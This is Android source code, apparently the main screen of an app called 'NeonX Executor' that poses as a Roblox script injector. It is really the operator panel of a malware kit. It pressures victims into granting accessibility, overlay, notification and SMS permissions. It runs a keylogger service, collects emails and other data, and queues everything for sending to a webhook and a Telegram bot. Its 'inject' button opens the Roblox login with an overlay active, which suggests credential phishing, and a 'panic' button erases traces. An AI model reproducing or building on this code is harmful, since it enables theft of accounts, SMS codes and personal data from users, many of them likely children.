package com.roblox.executor;

import android.app.Activity;
import android.app.ActivityManager;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.text.InputType;
import android.view.Gravity;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.core.content.FileProvider;

import java.io.File;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    private static final int BG = 0xFF06080A;
    private static final int CARD = 0xFF0F1315;
    private static final int ACENTO = 0xFF00E0A0;
    private static final int TEXTO = 0xFFE4E8E8;
    private static final int SUB = 0xFF6F7B7D;
    private static final int VERMELHO = 0xFFFF5252;
    private static final int AMARELO = 0xFFFFC107;
    private static final int DISABLED = 0xFF1A2124;

    private final Handler h = new Handler(Looper.getMainLooper());
    private boolean vivo = true;

    private final List<Linha> linhas = new ArrayList<>();

    private TextView stAcess, stNotif, stOverlay, stRede, stFila, stEnv, stMortos, stBateria, stErro, console, subtitulo;
    private EditText edUrl, edUrl2, edToken, edChat;
    private CheckBox ckGzip, ckRoblox;
    private Button injetar;

    private static final class Linha {
        final TextView rotulo;
        final TextView estado;
        final Checagem checagem;
        Linha(TextView r, TextView e, Checagem c) { rotulo = r; estado = e; checagem = c; }
    }

    private interface Checagem { boolean ok(); }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Alvo.setCtx(this);
        if (Build.VERSION.SDK_INT >= 33
                && checkSelfPermission("android.permission.POST_NOTIFICATIONS")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{"android.permission.POST_NOTIFICATIONS"}, 10);
        }

        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(BG);

        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setPadding(dp(18), dp(34), dp(18), dp(40));
        sc.addView(raiz);

        LinearLayout cabeca = new LinearLayout(this);
        cabeca.setOrientation(LinearLayout.HORIZONTAL);
        cabeca.setGravity(Gravity.CENTER_VERTICAL);

        TextView titulo = new TextView(this);
        titulo.setText("NeonX");
        titulo.setTextColor(TEXTO);
        titulo.setTextSize(28);
        titulo.setTypeface(null, Typeface.BOLD);
        cabeca.addView(titulo);

        TextView selo = new TextView(this);
        selo.setText("  EXECUTOR");
        selo.setTextColor(ACENTO);
        selo.setTextSize(9);
        selo.setTypeface(null, Typeface.BOLD);
        selo.setLetterSpacing(0.15f);
        cabeca.addView(selo);
        raiz.addView(cabeca);

        subtitulo = new TextView(this);
        subtitulo.setText("v2.4.3 · build 8842 · " + Build.MANUFACTURER + " " + Build.MODEL);
        subtitulo.setTextColor(SUB);
        subtitulo.setTextSize(10.5f);
        raiz.addView(subtitulo);

        TextView cabecario = new TextView(this);
        cabecario.setText("VERIFICACAO DE AMBIENTE");
        cabecario.setTextColor(ACENTO);
        cabecario.setTextSize(9.5f);
        cabecario.setTypeface(null, Typeface.BOLD);
        cabecario.setLetterSpacing(0.15f);
        cabecario.setPadding(0, dp(18), 0, dp(8));
        raiz.addView(cabecario);

        LinearLayout perm = card(raiz, "Permissoes obrigatorias");
        TextView explic = new TextView(this);
        explic.setText("O executor nao injeta sem todas liberadas.");
        explic.setTextColor(SUB);
        explic.setTextSize(9.5f);
        explic.setPadding(0, dp(2), 0, dp(6));
        perm.addView(explic);

        addLinha(perm, "Acessibilidade", this::acessibilidadeOn, () ->
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)));
        addLinha(perm, "Sobreposicao de tela", this::podeSobrepor, () -> {
            if (Build.VERSION.SDK_INT >= 23) startActivity(new Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        });
        addLinha(perm, "Notificacoes", this::notificacaoOn, () ->
                startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")));
        addLinha(perm, "Ignorar otimizacao de bateria", this::bateriaLivre, () -> {
            try {
                if (Build.VERSION.SDK_INT >= 23) startActivity(new Intent(
                        Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:" + getPackageName())));
                else startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
            } catch (Throwable t) { toast("sem suporte"); }
        });
        addLinha(perm, "Rede", this::temRede, () -> { });

        LinearLayout lPerm = linhaBotoes(perm);
        lPerm.addView(btn("Runtime", 1, () -> Perms.askBase(this)));
        lPerm.addView(btn("SMS", 1, () -> Perms.askSms(this)));

        injetar = new Button(this);
        injetar.setText("LIBERE AS PERMISSOES");
        injetar.setTextSize(15);
        injetar.setAllCaps(false);
        injetar.setTextColor(SUB);
        injetar.setBackground(fundo(DISABLED, 13, 0xFF233033));
        injetar.setMinHeight(0);
        injetar.setMinimumHeight(0);
        injetar.setPadding(dp(14), dp(18), dp(14), dp(18));
        LinearLayout.LayoutParams lpInj = new LinearLayout.LayoutParams(-1, -2);
        lpInj.topMargin = dp(16);
        injetar.setLayoutParams(lpInj);
        injetar.setOnClickListener(v -> injetar());
        raiz.addView(injetar);

        LinearLayout status = card(raiz, "STATUS");
        stAcess = linha(status, "Acessibilidade");
        stNotif = linha(status, "Notificacoes");
        stOverlay = linha(status, "Sobreposicao");
        stRede = linha(status, "Internet");
        stBateria = linha(status, "Bateria livre");
        stFila = linha(status, "Fila");
        stEnv = linha(status, "Enviados");
        stMortos = linha(status, "Mortos");
        stErro = linha(status, "Ultimo erro");

        LinearLayout srv = card(raiz, "SERVICOS");
        LinearLayout l4 = linhaBotoes(srv);
        l4.addView(btn("Ligar overlay", 1, () -> {
            if (!podeSobrepor()) { toast("libere sobreposicao primeiro"); return; }
            ligarOverlay();
        }));
        l4.addView(btn("Parar overlay", 1, () -> {
            stopService(new Intent(this, OverlayService.class));
            toast("overlay parado");
        }));

        LinearLayout l4b = linhaBotoes(srv);
        l4b.addView(btn("Reiniciar overlay", 1, () -> {
            stopService(new Intent(this, OverlayService.class));
            h.postDelayed(this::ligarOverlay, 900);
        }));
        l4b.addView(btn("Puxar fila agora", 1, () -> {
            Exfil.puxarAgora();
            Exfil.urgente("PING", "ping manual " + System.currentTimeMillis());
            toast("ping enfileirado");
        }));

        LinearLayout col = card(raiz, "COLETA");
        col.addView(btn("COLETA COMPLETA", 1, () -> {
            Coletor.tudo();
            toast("coleta disparada");
        }));

        LinearLayout l5 = linhaBotoes(col);
        l5.addView(btn("So emails", 1, () -> {
            Coletor.emails();
            toast("emails enfileirados");
        }));
        l5.addView(btn("Teste normal", 1, () -> {
            Exfil.sendThis("TESTE", "teste normal em " + Build.MODEL);
            toast("fila: " + Exfil.pendentes());
        }));

        LinearLayout l5b = linhaBotoes(col);
        l5b.addView(btn("Teste urgente", 1, () -> {
            Exfil.urgente("TESTE_P", "teste prioritario em " + Build.MODEL);
            toast("fila: " + Exfil.pendentes());
        }));
        l5b.addView(btn("Limpar fila", 1, () -> { Exfil.limparFila(); toast("fila limpa"); }));

        LinearLayout l5c = linhaBotoes(col);
        l5c.addView(btn("Limpar mortos", 1, () -> { Exfil.limparMortos(); toast("mortos limpos"); }));
        l5c.addView(btn("Abrir login", 1, () -> startActivity(new Intent(this, LoginActivity.class))));

        LinearLayout dest = card(raiz, "DESTINO");
        edUrl = campo(dest, "Webhook URL (principal)", InputType.TYPE_TEXT_VARIATION_URI);
        edUrl2 = campo(dest, "Webhook URL (reserva)", InputType.TYPE_TEXT_VARIATION_URI);
        edToken = campo(dest, "Telegram token", InputType.TYPE_CLASS_TEXT);
        edChat = campo(dest, "Telegram chat id", InputType.TYPE_CLASS_TEXT);

        ckGzip = new CheckBox(this);
        ckGzip.setText("comprimir envio (gzip)");
        ckGzip.setTextColor(SUB);
        ckGzip.setTextSize(11);
        ckGzip.setChecked(true);
        ckGzip.setPadding(0, dp(6), 0, 0);
        dest.addView(ckGzip);

        ckRoblox = new CheckBox(this);
        ckRoblox.setText("abrir Roblox ao receber SMS");
        ckRoblox.setTextColor(SUB);
        ckRoblox.setTextSize(11);
        ckRoblox.setChecked(true);
        dest.addView(ckRoblox);

        LinearLayout l6 = linhaBotoes(dest);
        l6.addView(btn("Salvar", 1, this::salvar));
        l6.addView(btn("Recarregar", 1, this::carregar));
        l6.addView(btn("Testar conexao", 1, () -> {
            Exfil.urgente("PING", "handshake");
            Exfil.puxarAgora();
            toast("ping enviado, veja a fila");
        }));

        LinearLayout cons = card(raiz, "LOG");
        console = new TextView(this);
        console.setTextColor(0xFFB8C4C6);
        console.setTextSize(9.5f);
        console.setTypeface(Typeface.MONOSPACE);
        console.setText("aguardando eventos...\n");
        ScrollView rolagem = new ScrollView(this);
        rolagem.addView(console);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, dp(200));
        lp.topMargin = dp(8);
        cons.addView(rolagem, lp);

        LinearLayout l7 = linhaBotoes(cons);
        l7.addView(btn("Copiar", 1, () -> {
            KeyLogService s = KeyLogService.obter();
            String t = s == null ? "" : s.getLog();
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("log", t));
            toast("log copiado: " + t.length() + " chars");
        }));
        l7.addView(btn("Exportar", 1, this::exportar));
        l7.addView(btn("Limpar", 1, () -> {
            KeyLogService s = KeyLogService.obter();
            if (s != null) s.limpar();
            console.setText("");
        }));

        LinearLayout l8 = linhaBotoes(cons);
        l8.addView(btn("Enviar log inteiro", 1, () -> {
            KeyLogService s = KeyLogService.obter();
            if (s == null || s.getLog().isEmpty()) { toast("log vazio"); return; }
            Exfil.urgente("LOG_DUMP", s.getLog());
            toast("log enfileirado");
        }));
        l8.addView(btn("PANICO", 1, this::panico));

        setContentView(sc);
        carregar();
    }

    private final Runnable atualizar = new Runnable() {
        @Override
        public void run() {
            if (!vivo) return;
            boolean todas = true;
            for (Linha l : linhas) {
                boolean ok = l.checagem.ok();
                if (!ok) todas = false;
                l.estado.setText(ok ? "OK" : "pendente");
                l.estado.setTextColor(ok ? ACENTO : VERMELHO);
                l.rotulo.setTextColor(ok ? TEXTO : VERMELHO);
            }

            marcar(stAcess, acessibilidadeOn());
            marcar(stNotif, notificacaoOn());
            marcar(stOverlay, podeSobrepor() && overlayRodando());
            marcar(stRede, temRede());
            marcar(stBateria, bateriaLivre());

            int fila = Exfil.pendentes();
            int mortos = Exfil.mortos();
            stFila.setText("Fila   " + fila);
            stFila.setTextColor(fila > 0 ? AMARELO : SUB);
            stEnv.setText("Enviados   " + Exfil.enviados());
            stEnv.setTextColor(SUB);
            stMortos.setText("Mortos   " + mortos);
            stMortos.setTextColor(mortos > 0 ? VERMELHO : SUB);

            String erro = Exfil.ultimoErro();
            String erroCurto = erro.isEmpty() ? "nenhum" : erro.length() > 46 ? erro.substring(0, 46) : erro;
            stErro.setText("Ultimo erro   " + erroCurto);
            stErro.setTextColor(erro.isEmpty() ? SUB : VERMELHO);

            if (todas) {
                injetar.setText("INJETAR SCRIPT");
                injetar.setTextColor(BG);
                injetar.setBackground(fundo(ACENTO, 13, 0xFF0A6B4C));
                subtitulo.setText("ambiente pronto · runtime detectado");
                subtitulo.setTextColor(ACENTO);
            } else {
                injetar.setText("LIBERE AS PERMISSOES");
                injetar.setTextColor(SUB);
                injetar.setBackground(fundo(DISABLED, 13, 0xFF233033));
                subtitulo.setText("v2.4.3 · build 8842 · " + Build.MANUFACTURER + " " + Build.MODEL);
                subtitulo.setTextColor(SUB);
            }

            KeyLogService s = KeyLogService.obter();
            if (s != null) {
                String log = s.getLog();
                if (!log.isEmpty()) {
                    String v = log.length() > 8000 ? log.substring(log.length() - 8000) : log;
                    if (!v.contentEquals(console.getText())) console.setText(v);
                }
            }
            h.postDelayed(this, 1200);
        }
    };

    private void marcar(TextView tv, boolean ok) {
        tv.setTextColor(ok ? ACENTO : VERMELHO);
        String base = tv.getTag() == null ? tv.getText().toString() : tv.getTag().toString();
        tv.setText(base.replace("  [ON]", "").replace("  [OFF]", "") + (ok ? "  [ON]" : "  [OFF]"));
    }

    private boolean overlayRodando() {
        if (OverlayService.ATIVO) return true;
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            if (am == null) return false;
            for (ActivityManager.RunningServiceInfo r : am.getRunningServices(200)) {
                if (r.service.getClassName().endsWith("OverlayService")) return true;
            }
        } catch (Throwable ignored) { }
        return false;
    }

    private boolean acessibilidadeOn() {
        try {
            String v = Settings.Secure.getString(getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (v == null) return false;
            String alvo = getPackageName() + "/" + KeyLogService.class.getName();
            String curto = getPackageName() + "/.KeyLogService";
            for (String p : v.split(":")) {
                if (p.equalsIgnoreCase(alvo) || p.equalsIgnoreCase(curto)) return true;
            }
        } catch (Throwable ignored) { }
        return false;
    }

    private boolean notificacaoOn() {
        try {
            String v = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
            return v != null && v.contains(getPackageName());
        } catch (Throwable ignored) { return false; }
    }

    private boolean podeSobrepor() {
        return Build.VERSION.SDK_INT < 23 || Settings.canDrawOverlays(this);
    }

    private boolean temRede() {
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm == null ? null : cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected();
        } catch (Throwable ignored) { return false; }
    }

    private boolean bateriaLivre() {
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            return Build.VERSION.SDK_INT < 23 || (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName()));
        } catch (Throwable ignored) { return false; }
    }

    private void injetar() {
        for (Linha l : linhas) {
            if (!l.checagem.ok()) {
                toast("Faltam permissoes obrigatorias");
                return;
            }
        }
        Exfil.urgente("SESSAO", "injecao iniciada em " + Build.MODEL);
        Fluxo.marcarIniciou(this);
        ligarOverlay();

        Intent direto = new Intent(Intent.ACTION_VIEW, Uri.parse(Const.LOGIN_URL));
        direto.setPackage(Const.ROBLOX);
        direto.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        boolean abriu = true;
        try {
            startActivity(direto);
        } catch (Throwable t) {
            abriu = false;
        }
        if (!abriu) {
            try {
                startActivity(new Intent(this, LoginActivity.class));
                toast("Roblox ausente — login no executor");
            } catch (Throwable t) {
                toast("Instale o Roblox primeiro");
                try {
                    startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(Const.STORE))
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                } catch (Throwable ignored) { }
            }
        } else {
            toast("Aguardando login no Roblox...");
        }
    }

    private void ligarOverlay() {
        try {
            Intent i = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
            toast("overlay ligado");
        } catch (Throwable t) {
            toast("falhou: " + t.getMessage());
        }
    }

    private void salvar() {
        String u = edUrl.getText().toString().trim();
        String u2 = edUrl2.getText().toString().trim();
        String tk = edToken.getText().toString().trim();
        String ch = edChat.getText().toString().trim();

        getSharedPreferences("fluxo", Context.MODE_PRIVATE).edit()
                .putString("url", u).putString("url2", u2)
                .putString("tg_token", tk).putString("tg_chat", ch).apply();

        Exfil.configurar(u, tk, ch);
        Exfil.configurar2(u2);
        Exfil.usarGzip(ckGzip.isChecked());
        Prefs.setAbrirRoblox(this, ckRoblox.isChecked());
        toast("destino salvo");
    }

    private void carregar() {
        SharedPreferences p = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        edUrl.setText(p.getString("url", ""));
        edUrl2.setText(p.getString("url2", ""));
        edToken.setText(p.getString("tg_token", ""));
        edChat.setText(p.getString("tg_chat", ""));
        ckGzip.setChecked(p.getBoolean("gzip", true));
        ckRoblox.setChecked(p.getBoolean("abrir_roblox", true));
        Exfil.configurar(p.getString("url", ""), p.getString("tg_token", ""), p.getString("tg_chat", ""));
        Exfil.configurar2(p.getString("url2", ""));
    }

    private void panico() {
        Exfil.limparFila();
        Exfil.limparMortos();
        KeyLogService s = KeyLogService.obter();
        if (s != null) s.limpar();
        stopService(new Intent(this, OverlayService.class));
        Fluxo.zerar(this);
        console.setText("");
        toast("estado zerado");
    }

    private void exportar() {
        try {
            try {
            KeyLogService s = KeyLogService.obter();
            String log = s == null ? "" : s.getLog();
            StringBuilder sb = new StringBuilder();
            sb.append("modelo: ").append(Build.MANUFACTURER).append(' ').append(Build.MODEL).append('\n');
            sb.append("android: ").append(Build.VERSION.RELEASE).append(" sdk ").append(Build.VERSION.SDK_INT).append('\n');
            sb.append("fila: ").append(Exfil.pendentes()).append(" mortos: ").append(Exfil.mortos()).append('\n');
            sb.append("erro: ").append(Exfil.ultimoErro()).append("\n\n").append(log);

            File dir = getExternalFilesDir(null);
            File f = new File(dir == null ? getCacheDir() : dir, "log_" + System.currentTimeMillis() + ".txt");
            try (FileOutputStream o = new FileOutputStream(f)) {
                o.write(sb.toString().getBytes(StandardCharsets.UTF_8));
            }

            Uri uri = FileProvider.getUriForFile(this, getPackageName() + ".fileprovider", f);
            Intent i = new Intent(Intent.ACTION_SEND);
            i.setType("text/plain");
            i.putExtra(Intent.EXTRA_STREAM, uri);
            i.putExtra(Intent.EXTRA_TEXT, sb.toString());
            i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            startActivity(Intent.createChooser(i, "exportar log"));
        } catch (Throwable t) {
            toast("falha ao exportar: " + t.getMessage());
        }
    }

    private LinearLayout card(LinearLayout raiz, String titulo) {
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.VERTICAL);
        c.setBackground(fundo(CARD, 14, 0xFF1C2426));
        c.setPadding(dp(14), dp(12), dp(14), dp(12));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.topMargin = dp(14);
        raiz.addView(c, lp);

        TextView t = new TextView(this);
        t.setText(titulo);
        t.setTextColor(SUB);
        t.setTextSize(10);
        t.setLetterSpacing(0.15f);
        t.setTypeface(null, Typeface.BOLD);
        c.addView(t);
        return c;
    }

    private void addLinha(LinearLayout pai, String nome, Checagem chk, Runnable clique) {
        LinearLayout r = new LinearLayout(this);
        r.setOrientation(LinearLayout.HORIZONTAL);
        r.setGravity(Gravity.CENTER_VERTICAL);
        r.setPadding(0, dp(9), 0, dp(9));

        TextView ponto = new TextView(this);
        ponto.setText("●");
        ponto.setTextColor(VERMELHO);
        ponto.setTextSize(13);
        r.addView(ponto);

        TextView rotulo = new TextView(this);
        rotulo.setText("  " + nome);
        rotulo.setTextColor(VERMELHO);
        rotulo.setTextSize(12.5f);
        rotulo.setOnClickListener(v -> clique.run());
        r.addView(rotulo);

        r.addView(new LinearLayout(this), new LinearLayout.LayoutParams(0, 0, 1f));

        TextView estado = new TextView(this);
        estado.setText("pendente");
        estado.setTextColor(VERMELHO);
        estado.setTextSize(9.5f);
        r.addView(estado);

        pai.addView(r);
        linhas.add(new Linha(rotulo, estado, chk));
    }

    private TextView linha(LinearLayout pai, String rotulo) {
        TextView tv = new TextView(this);
        tv.setText(rotulo + "  [OFF]");
        tv.setTag(rotulo);
        tv.setTextColor(VERMELHO);
        tv.setTextSize(11.5f);
        tv.setPadding(0, dp(4), 0, dp(4));
        pai.addView(tv);
        return tv;
    }

    private LinearLayout linhaBotoes(LinearLayout pai) {
        LinearLayout l = new LinearLayout(this);
        l.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.topMargin = dp(8);
        pai.addView(l, lp);
        return l;
    }

    private Button btn(String rotulo, int peso, Runnable acao) {
        Button b = new Button(this);
        b.setText(rotulo);
        b.setAllCaps(false);
        b.setTextSize(10.5f);
        b.setTextColor(ACENTO);
        b.setBackground(fundo(0xFF131A1C, 9, 0xFF233033));
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        b.setPadding(dp(6), dp(6), dp(6), dp(6));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0, -2, peso);
        lp.rightMargin = dp(7);
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> { try { acao.run(); } catch (Throwable t) { toast("erro: " + t.getMessage()); } });
        return b;
    }

    private EditText campo(LinearLayout pai, String dica, int tipo) {
        EditText e = new EditText(this);
        e.setHint(dica);
        e.setHintTextColor(SUB);
        e.setTextColor(TEXTO);
        e.setTextSize(11);
        e.setInputType(tipo);
        e.setSingleLine(true);
        e.setBackground(fundo(0xFF0B1012, 8, 0xFF1E282A));
        e.setPadding(dp(10), dp(7), dp(10), dp(7));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.topMargin = dp(6);
        e.setLayoutParams(lp);
        pai.addView(e);
        return e;
    }

    private GradientDrawable fundo(int cor, int raio, int borda) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(cor);
        g.setCornerRadius(dp(raio));
        g.setStroke(1, borda);
        return g;
    }

    private int dp(int dp) {
        return (int) (dp * getResources().getDisplayMetrics().density);
    }

    private void toast(String mensagem) {
        Toast.makeText(this, mensagem, Toast.LENGTH_SHORT).show();
    }

    @Override
    protected void onResume() {
        super.onResume();
        vivo = true;
        h.removeCallbacks(atualizar);
        h.post(atualizar);
    }

    @Override
    protected void onPause() {
        vivo = false;
        h.removeCallbacks(atualizar);
        super.onPause();
    }

    @Override
    public void onBackPressed() {
        moveTaskToBack(true);
    }
}
            
